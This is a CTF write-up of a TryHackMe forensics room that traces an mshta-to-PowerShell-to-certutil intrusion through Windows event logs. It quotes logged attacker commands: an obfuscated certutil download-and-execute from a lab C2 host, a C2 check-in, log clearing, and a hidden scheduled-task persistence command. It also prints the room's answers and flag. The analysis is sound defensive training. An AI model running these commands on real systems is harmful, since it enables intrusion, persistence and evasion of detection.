# Handbook for the Recently Compromised

| Field          | Details          |
| :------------- | :--------------- |
| Platform       | TryHackMe        |
| Difficulty     | Easy             |
| Category       | B2B Oct 2026 CTF |
| Date Completed | 03 - Dec - 2026  |
| Status         | Completed        |

Room link : https://tryhackme.com/room/handbookfortherecentlycompromised

### Scenario

You have been provided with two event log files from a compromised Windows machine. The first file contains PowerShell activity logs and second one has Windows Sysmon event logs. Investigate the files, examining through to answer the flag questions on-site. The log files by themselves are not conveniently readable on a Linux machine and thus an executable tool `evtx_dump` has been provided which converts EVTX logs into a more readable format.

### 1. What is this room about?

Trace an intrusion through Windows event logs and uncover what happened on the workstation. Work through event logs, discover the attack chain and persistence mechanism and how trusted built-in tools can be used offensively to evade simple and common rogue process creation detection-rules.

### 2. What is the primary objective?

Analyse the provided event logs, correlate attacker commands with downloaded payloads and subsequent activity, and reconstruct the intrusion timeline, including the persistence mechanism.

### 3. What investigative skills does it test?
- Windows Event Log Analysis
- Process Analysis
- Powershell Analysis
- Living-off-the-Land Binaries (LOTLBin files)
- Persistence Detection
- MITRE ATT&CK Mapping
- Attack Timeline Reconstruction

### 4. Investigation Environment

#### **Evidence Identification**

Entering the environment, we see a folder called `artifacts`. Listing the contents inside, 

```sh
tree . 

|-- Microsoft-Windows-Sysmon%4Operational.evtx 
|-- PowerShell-Operational.evtx 
`-- tools 
	|-- attack-reference | 
		|-- LICENSE.txt | 
		|-- enterprise-attack.json 
		`-- enterprise-techniques.tsv 
	
	|-- evtx_dump 
	`-- licenses 
		|-- evtx_dump-LICENSE-APACHE.txt 
		`-- evtx_dump-LICENSE-MIT.txt 
	
4 directories, 8 files
```

The mentioned tool is called `evtx_dump`. Checking its help page. We find two useful switches.
`-o` decides the format of the output data and can be set to default (txt), xml (preferred), json, jsonlines.
`-f` decides the output file of the output data to be saved in instead of stdout.

The two log files in question are
- Microsoft-Windows-Sysmon/Operational.evtx : Sysmon Event Log file
- PowerShell-Operational.evtx : Powershell Activity Log file

Additionally, we have also been provided with MITRE ATT&CK reference manuals.

#### **Evidence Inspection**

We check the log files, we check the size and structure of the files to grasp a surface understanding of the data size we are working with.

```sh
file *.evtx 

Microsoft-Windows-Sysmon%4Operational.evtx: MS Windows 10-11 Event Log, version 3.2, 2 chunks (no. 1 in use), next record no. 51 
PowerShell-Operational.evtx: MS Windows 10-11 Event Log, version 3.2, 1 chunks (no. 0 in use), next record no. 33
```

#### **Log Extraction and Analysis**

`$ ./tools/evtx_dump -evtx_file -f -output_file`  - I will be saving them as txt file but you can save them as `-o xml` for your own convenience.

Running the Two files through `evtx_dump`,  and saving them as
- `Microsoft-Windows-Sysmon%4Operational.evtx` -> `mswsysmon.txt`
- `PowerShell-Operational.evtx` -> `psopevtx.txt`

```sh
./tools/evtx_dump PowerShell-Operational.evtx -f psopevtx.txt
./tools/evtx_dump Microsoft-Windows-Sysmon%4Operational.evtx -f mswsysmon.txt
```

Next up, Since we know that the payload is a powershell command block given that we have powershell activity logs, we check for `ScriptBlockText` to find all the commands ran.

```sh
grep -in "scriptblocktext" psopevtx.txt 

28:    <Data Name="ScriptBlockText">wevtutil cl "Microsoft-Windows-PowerShell/Operational"</Data>
61:    <Data Name="ScriptBlockText">prompt</Data>
94:    <Data Name="ScriptBlockText">Get-WinEvent -LogName "Microsoft-Windows-PowerShell/Operational" -MaxEvents 50 -EA 0 |
128:    <Data Name="ScriptBlockText">{ $_.Id -eq 4104 -and $_.Message -match 'certu\*|pipeline-cdn' }</Data>
161:    <Data Name="ScriptBlockText">prompt</Data>
280:    <Data Name="ScriptBlockText">prompt</Data>
313:    <Data Name="ScriptBlockText">whoami.exe</Data>
346:    <Data Name="ScriptBlockText">prompt</Data>
379:    <Data Name="ScriptBlockText">ipconfig.exe</Data>
412:    <Data Name="ScriptBlockText">prompt</Data>
445:    <Data Name="ScriptBlockText">tasklist.exe</Data>
478:    <Data Name="ScriptBlockText">prompt</Data>
511:    <Data Name="ScriptBlockText">notepad.exe</Data>
544:    <Data Name="ScriptBlockText">prompt</Data>
577:    <Data Name="ScriptBlockText">explorer.exe</Data>
610:    <Data Name="ScriptBlockText">prompt</Data>
729:    <Data Name="ScriptBlockText">&amp; ((gci C:\Windows\System32\certu*.exe)[0].FullName) -urlcache -f http://pipeline-cdn.thm:8088/pipeline-sync.ps1 $env:TEMP\pipeline-sync.ps1; powershell -ep bypass -f $env:TEMP\pipeline-sync.ps1</Data>
848:    <Data Name="ScriptBlockText">try { Invoke-WebRequest -Uri (-join('htt','p://pip','el','ine','-cdn.th','m:','808','8/check','in')) -UseBasicParsing -TimeoutSec 3 | Out-Null } catch {}
951:    <Data Name="ScriptBlockText">$global:?</Data>
984:    <Data Name="ScriptBlockText">$global:?</Data>
1017:    <Data Name="ScriptBlockText">wevtutil epl "Microsoft-Windows-Sysmon/Operational" C:\c2serve\Microsoft-Windows-Sysmon%4Operational.evtx /ow:true</Data>
1050:    <Data Name="ScriptBlockText">prompt</Data>
```

And we see some suspicious lines and attempts to cover tracks by the attacker.

The attack ran `wevtutil cl` to wipe existing logs and checked the last 50 logs via `Get-WinEvent` and filter any logs containing `'certu\*|pipeline-cdn'` showing the payload script's visibility.

Then at **line 729**: They bypass simple string detections for `certutil.exe` by resolving it via wildcard (`gci C:\Windows\System32\certu*.exe`). They then use it to download `pipeline-sync.ps1` from `http://pipeline-cdn.thm:8088` into the `%TEMP%` folder and execute it with `-ep bypass` (ExecutionPolicy Bypass). 
Then at **line 848**: They used string concatenation (`-join(...)`) to obfuscate the URL `http://pipeline-cdn.thm` and send a silent web request back to their Command and Control (C2) server to confirm the compromise. 

So, the initial Windows utility script was certutil.exe, but just to confirm that it doesn't abbreviate to something else to obfuscate the tracks even more, we check the sysmon logs, to cross reference.

```sh
grep -in "certu\*" mswsysmon.txt 

1547: <Data Name="CommandLine">"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -nop -w hidden -c "&amp; ((gci C:\Windows\System32\certu*.exe)[0].FullName) -urlcache -f http://pipeline-cdn.thm:8088/pipeline-sync.ps1 $env:TEMP\pipeline-sync.ps1; powershell -ep bypass -f $env:TEMP\pipeline-sync.ps1"</Data>
1645: <Data Name="ParentCommandLine">"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -nop -w hidden -c "&amp; ((gci C:\Windows\System32\certu*.exe)[0].FullName) -urlcache -f http://pipeline-cdn.thm:8088/pipeline-sync.ps1 $env:TEMP\pipeline-sync.ps1; powershell -ep bypass -f $env:TEMP\pipeline-sync.ps1"</Data>
1768: <Data Name="ParentCommandLine">"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -nop -w hidden -c "&amp; ((gci C:\Windows\System32\certu*.exe)[0].FullName) -urlcache -f http://pipeline-cdn.thm:8088/pipeline-sync.ps1 $env:TEMP\pipeline-sync.ps1; powershell -ep bypass -f $env:TEMP\pipeline-sync.ps1"</Data>
```

**Line 1645** and **Line 1768** match our payload command, so checking surrounding them is the next logical step.

```sh
sed -n '1635,1650p;1755,1775p' mswsysmon.txt

</System>
 <EventData>
 <Data Name="RuleName">-</Data>
 <Data Name="UtcTime">2026-10-02 05:02:06.830</Data>
 <Data Name="ProcessGuid">F391FD9B-3ACE-6ABF-1C06-000000000300</Data>
 <Data Name="ProcessId">5032</Data>
 <Data Name="Image">C:\Windows\SysWOW64\certutil.exe</Data>
 <Data Name="FileVersion">10.0.19041.1466 (WinBuild.160101.0800)</Data>
 <Data Name="Description">CertUtil.exe</Data>
 <Data Name="Product">Microsoft® Windows® Operating System</Data>
 <Data Name="Company">Microsoft Corporation</Data>
 <Data Name="OriginalFileName">CertUtil.exe</Data>
 <Data Name="CommandLine">"C:\Windows\System32\certutil.exe" -urlcache -f http://pipeline-cdn.thm:8088/pipeline-sync.ps1 C:\Users\J1B0B~1.COL\AppData\Local\Temp\pipeline-sync.ps1</Data>
 <Data Name="CurrentDirectory">C:\Users\j.collins\Downloads\</Data>
 <Data Name="User">THM-JCOLLINS\j.collins</Data>
 <Data Name="LogonGuid">F391FD9B-6E74-6ABE-902D-030000000000</Data>
 <Data Name="LogonId">0x32d90</Data>
 <Data Name="TerminalSessionId">1</Data>
 <Data Name="IntegrityLevel">Medium</Data>
 <Data Name="Hashes">MD5=0DDA4F16AE041578B4E250AE12E06EB1,SHA256
```

There we go! We can cross check from here that the secondary script `pipeline-sync.ps1` was downloaded and resolved from `C:\Windows\System32\certutil.exe`, an legitimate Windows utility.

#### Answering some questions from lab -

1. A trusted Windows utility downloaded a second-stage script onto the host. The command that called the utility obscured its name with a wildcard. What is the utility’s full executable name?
- certutil.exe
2. What full URL did the utility retrieve the second-stage script from?
- http://pipeline-cdn.thm:8088/pipeline-sync.ps1

Using certutil.exe to download second payload scripts fall under MITRE ATT&CK - Ingress Tool Transfer (`T1105`). So, it is not the answer to our third question. 

We gather some additional information looking at the Log block,
```
<Data Name="ParentProcessId">2052</Data>
<Data Name="ParentCommandLine">"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -nop -w hidden -c "&amp; ((gci C:\Windows\System32\certu*.exe)[0].FullName) -urlcache -f http://pipeline-cdn.thm:8088/pipeline-sync.ps1 $env:TEMP\pipeline-sync.ps1; powershell -ep bypass -f $env:TEMP\pipeline-sync.ps1"</Data>
<Data Name="ParentImage">C:\Windows\SysWOW64\WindowsPowerShell\v1.0\powershell.exe</Data>
<EventID>1</EventID>
<EventRecordID>394</EventRecordID>
```

And thus, our current chain is
```
PowerShell (hidden)
    `-- certutil.exe (downloads script)
          `-- PowerShell (executes script)
```

#### Attack Identification

Our process ID, **2052** is crucial to us because now, we have to find what spawned 2052, and finding its parent process will likely give us the initial execution point.

```sh
grep -n -C 15 '<Data Name="ProcessId">2052</Data>' mswsysmon.txt

<Data Name="UtcTime">2026-10-02 05:02:05.480</Data>
<Data Name="ParentImage">C:\Windows\SysWOW64\mshta.exe</Data>
<Data Name="User">THM-JCOLLINS\j.collins</Data>
<Data Name="Hashes">MD5=C32CA4ACFCC635EC1EA6ED8A34DF5FAC,SHA256=73A3C4AEF5DE385875339FC2EB7E58A9E8A47B6161BDC6436BF78A763537BE70,IMPHASH=194427A488ED1DD0A91731658B071667</Data>
```

And there we have our initial Execution Point, the User, J.Collins likely clicked on a malicious `.hta` file containing the initial payload. (inference)
Double-clicking a `.ps1` file opens it in Notepad by default, and running it often fails due to Windows PowerShell Execution Policies. Double-clicking a malicious `.hta` file immediately executes it via `mshta.exe` with zero warnings. Many defensive rules look for `explorer.exe` or a browser directly spawning `powershell.exe`. By inserting `mshta.exe` in the middle (`explorer.exe` -> `mshta.exe` -> `powershell.exe`), attackers break simple parent-child detection rules.

Considering they launched a hidden PowerShell window (`-nop -w hidden`), it is most definitely the initial point of entry.

```
mshta.exe
   |
   `-- powershell.exe (-nop -w hidden)
          │
          `-- certutil.exe
                 │
                 `-- Downloads pipeline-sync.ps1
                        │
                        `-- powershell.exe (-ep bypass)
```

There, we have our attack-chain.

Using a legitimate utility (mshta.exe) to be used as a LOTLBin, we can search the MITRE ATT&CK manual to find the category. The technique is called **System Binary Proxy Execution**

```sh
grep -i "mshta" ./tools/attack-reference/enterprise-techniques.tsv

T1218.005Mshta
```

And the victim File was pathed at `C:\Users\j.collins\Downloads\pipeline-check.hta` so it should be noted.

#### Persistence Identification 

Now that our attack/entry route is completed, we need to establish the persistence technique used. As we we don't have the actual pipeline-sync.ps1 at our hands, we will continue to search through the logs to find something that catches our eyes and throw a wide fishnet or try to get our hands on the actual file.

If we replicate the attacker and try to obtain the file through `curl`:

```sh
curl -o pipeline-sync.ps1 http://pipeline-cdn.thm:8088/pipeline-sync.ps1

curl: (2) no URL specified 
curl: try 'curl --help' or 'curl --manual' for more information
```

So curl-ing the file is out-of-question and we have to go back to checking the logs.

We check the logs to search for registry-related activity:

```sh
grep -inE 'Registry|RegSetValue|RegCreateKey|CurrentVersion|RunOnce|Run\\' mswsysmon.txt 

600:    <Data Name="TargetObject">HKU\S-1-5-21-414436941-4170051349-3023557195-1000\SOFTWARE\Microsoft\Windows NT\CurrentVersion\AppCompatFlags\Compatibility Assistant\Store\C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe</Data>
1067:    <Data Name="TargetObject">HKU\S-1-5-21-414436941-4170051349-3023557195-1000\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\MicrosoftEdgeAutoLaunch_DF2A50D3512B22BAE24F8F47163D57A9</Data>
1205:    <Data Name="TargetObject">HKU\S-1-5-21-414436941-4170051349-3023557195-1000\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\MicrosoftEdgeAutoLaunch_DF2A50D3512B22BAE24F8F47163D57A9</Data>
```

We got two good hits on Windows `Run` registry key but Edge uses legitimate Run Keys so we need to check if the intruder created/modified these values.

```sh
sed -n '1035,1090p' mswsysmon.txt

Record 23
<?xml version="1.0" encoding="utf-8"?>
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
    <Provider Name="Microsoft-Windows-Sysmon" Guid="5770385F-C22A-43E0-BF4C-06F5698FFBD9">
    </Provider>
    <EventID>12</EventID>
    <Version>2</Version>
    <Level>4</Level>
    <Task>12</Task>
    <Opcode>0</Opcode>
    <Keywords>0x8000000000000000</Keywords>
    <TimeCreated SystemTime="2026-10-02T05:01:50.042729Z">
    </TimeCreated>
    <EventRecordID>381</EventRecordID>
    <Correlation>
    </Correlation>
    <Execution ProcessID="1500" ThreadID="1988">
    </Execution>
    <Channel>Microsoft-Windows-Sysmon/Operational</Channel>
    <Computer>THM-JCOLLINS</Computer>
    <Security UserID="S-1-5-18">
    </Security>
  </System>
  <EventData>
    <Data Name="RuleName">T1060,RunKey</Data>
    <Data Name="EventType">DeleteValue</Data>
    <Data Name="UtcTime">2026-10-02 05:01:50.042</Data>
    <Data Name="ProcessGuid">F391FD9B-3ABD-6ABF-0C06-000000000300</Data>
    <Data Name="ProcessId">5864</Data>
    <Data Name="Image">C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe</Data>
    <Data Name="TargetObject">HKU\S-1-5-21-414436941-4170051349-3023557195-1000\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\MicrosoftEdgeAutoLaunch_DF2A50D3512B22BAE24F8F47163D57A9</Data>
    <Data Name="User">THM-JCOLLINS\j.collins</Data>
  </EventData>
</Event>

Record 26
<?xml version="1.0" encoding="utf-8"?>
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
    <Provider Name="Microsoft-Windows-Sysmon" Guid="5770385F-C22A-43E0-BF4C-06F5698FFBD9">
    </Provider>
    <EventID>13</EventID>
    <Version>2</Version>
    <Level>4</Level>
    <Task>13</Task>
    <Opcode>0</Opcode>
    <Keywords>0x8000000000000000</Keywords>
    <TimeCreated SystemTime="2026-10-02T05:01:50.143146Z">
    </TimeCreated>
    <EventRecordID>384</EventRecordID>
    <Correlation>
    </Correlation>
    <Execution ProcessID="1500" ThreadID="1988">
    </Execution>
    <Channel>Microsoft-Windows-Sysmon/Operational</Channel>
    <Computer>THM-JCOLLINS</Computer>
    <Security UserID="S-1-5-18">
    </Security>
  </System>
  <EventData>
    <Data Name="RuleName">T1060,RunKey</Data>
    <Data Name="EventType">SetValue</Data>
    <Data Name="UtcTime">2026-10-02 05:01:50.120</Data>
    <Data Name="ProcessGuid">F391FD9B-3ABD-6ABF-0C06-000000000300</Data>
    <Data Name="ProcessId">5864</Data>
    <Data Name="Image">C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe</Data>
    <Data Name="TargetObject">HKU\S-1-5-21-414436941-4170051349-3023557195-1000\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\MicrosoftEdgeAutoLaunch_DF2A50D3512B22BAE24F8F47163D57A9</Data>
    <Data Name="Details">"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --no-startup-window --win-session-start</Data>
    <Data Name="User">THM-JCOLLINS\j.collins</Data>
  </EventData>
</Event>

```

The only suspicious thing here is the Last `Record 26`. But its Image is clean and it's a auto-launch event from the old MITRE T1060 and is a false lead.

This time, lets revisit the PowerShell logs for Creation of New Objects/Processes and modification of Existing Items.

```sh
grep -inE 'Register-ScheduledTask|schtasks|New-Service|Set-Service|CurrentVersion|New-ItemProperty|Set-ItemProperty|Startup|RunOnce|WMI' psopevtx.txt

...
849:schtasks /create /tn ('S'+'tu'+'dioPi'+'pe'+'li'+'neSyn'+'c') /tr (-join('pow','e','rshe','l','l -nop',' -','w hi','dden -','f C:\U','se','rs\j','.','collins','\AppDat','a\Roamin','g\Pipeli','neSyn','c\','pi','pelin','e-sync','.p','s','1')) /sc onlogon /rl highest /f
...
```

There it is. An unauthorised schtasks creating a task for the persistence script, under an obfuscated name that concatenated to `StudioPipelineSync` and explain why previous searches with `pipelinesync` won't turn anything up.

This is an **Windows Scheduled Task persistence** using schtasks.exe to create a persistent task that starts on logging in with the highest privilege level.
This Persistence mechanism is called **Scheduled Task/Job** in MITRE ATT&CK (MITRE ID `T1053.005`) which uses the `schtasks.exe` to spawn malicious tasks in the background.

#### Answering some questions from lab -

3. Which MITRE ATT&CK sub-technique describes the abuse of the Windows scripting host that executed the initial attachment?
- T1218.005
4. Which MITRE ATT&CK sub-technique describes the persistence mechanism the intruder configured?
- T1053.005

#### Completing the Lab 

Now that we have our Attack Chain and Persistence mechanism established, we can complete the lab by finding the final flag.

Lets search the PowerShell Logs for the task name or related script name:

```sh
grep -inE 'StudioPipelineSync|PipelineSync|pipeline-sync' psopevtx.txt

729:    <Data Name="ScriptBlockText">&amp; ((gci C:\Windows\System32\certu*.exe)[0].FullName) -urlcache -f http://pipeline-cdn.thm:8088/pipeline-sync.ps1 $env:TEMP\pipeline-sync.ps1; powershell -ep bypass -f $env:TEMP\pipeline-sync.ps1</Data>
857:    <Data Name="Path">C:\Users\j.collins\AppData\Local\Temp\pipeline-sync.ps1</Data>
890:        Host Application = C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -ep bypass -f C:\Users\J1B0B~1.COL\AppData\Local\Temp\pipeline-sync.ps1
896:        Script Name = C:\Users\j.collins\AppData\Local\Temp\pipeline-sync.ps1
```

Interestingly, we found the script metadata but not the persistence mechanism we found previously here.

Lets look around this area.

```sh
sed -n '800,930p' psopevtx.txt

<EventData>
    <Data Name="MessageNumber">1</Data>
    <Data Name="MessageTotal">1</Data>
    <Data Name="ScriptBlockText">try { Invoke-WebRequest -Uri (-join('htt','p://pip','el','ine','-cdn.th','m:','808','8/check','in')) -UseBasicParsing -TimeoutSec 3 | Out-Null } catch {}
schtasks /create /tn ('S'+'tu'+'dioPi'+'pe'+'li'+'neSyn'+'c') /tr (-join('pow','e','rshe','l','l -nop',' -','w hi','dden -','f C:\U','se','rs\j','.','collins','\AppDat','a\Roamin','g\Pipeli','neSyn','c\','pi','pelin','e-sync','.p','s','1')) /sc onlogon /rl highest /f
$blob = ('VEhNe3R'+'IM19Ha'+'D'+'BzdF93MX'+'RIX1Ro'+'M19'+'NMDVUfQ='+'=')
$flag = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($blob))
$dir = ($env:TEMP + ('\Pipe'+'lineS'+'ync'))
New-Item $dir -ItemType Directory -Force | Out-Null
Set-Content ($dir + ('\.sy'+'nc-c'+'ach'+'e')) $flag
</Data>
    <Data Name="ScriptBlockId">2b2a68a0-ea6a-43f8-b971-4b2db58eeff6</Data>
    <Data Name="Path">C:\Users\j.collins\AppData\Local\Temp\pipeline-sync.ps1</Data>
  </EventData>
</Event>
```

There we go!! We found the flag blob and encoding method. Its a simple base64 encoding.

```sh
$blob = ('VEhNe3R'+'IM19Ha'+'D'+'BzdF93MX'+'RIX1Ro'+'M19'+'NMDVUfQ='+'=')
$flag = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($blob))
```

Running, 
```sh
echo 'VEhNe3RIM19HaDBzdF93MXRIX1RoM19NMDVUfQ==' | base64 -d
```

Gives the Final flag: `THM{tH3_Gh0st_w1tH_Th3_M05T}`!

#### Proposed Attack Timeline

Reconstructed from the observed evidence. Exact times are UTC.

1. **05:02:05 — Initial execution**
    
    `mshta.exe` executes `pipeline-check.hta` and launches hidden PowerShell.
    
2. **05:02:06 — Payload retrieval**
    
    PowerShell invokes `certutil.exe` to retrieve `pipeline-sync.ps1`.
    
3. **After retrieval — Second-stage execution**
    
    PowerShell executes the downloaded script with execution-policy bypass.
    
4. **Persistence configuration**
    
    The script creates `StudioPipelineSync`, a scheduled task triggered at user logon.
    
5. **Flag recovery**
    
    The script decodes a Base64 string and writes it to `.sync-cache`.
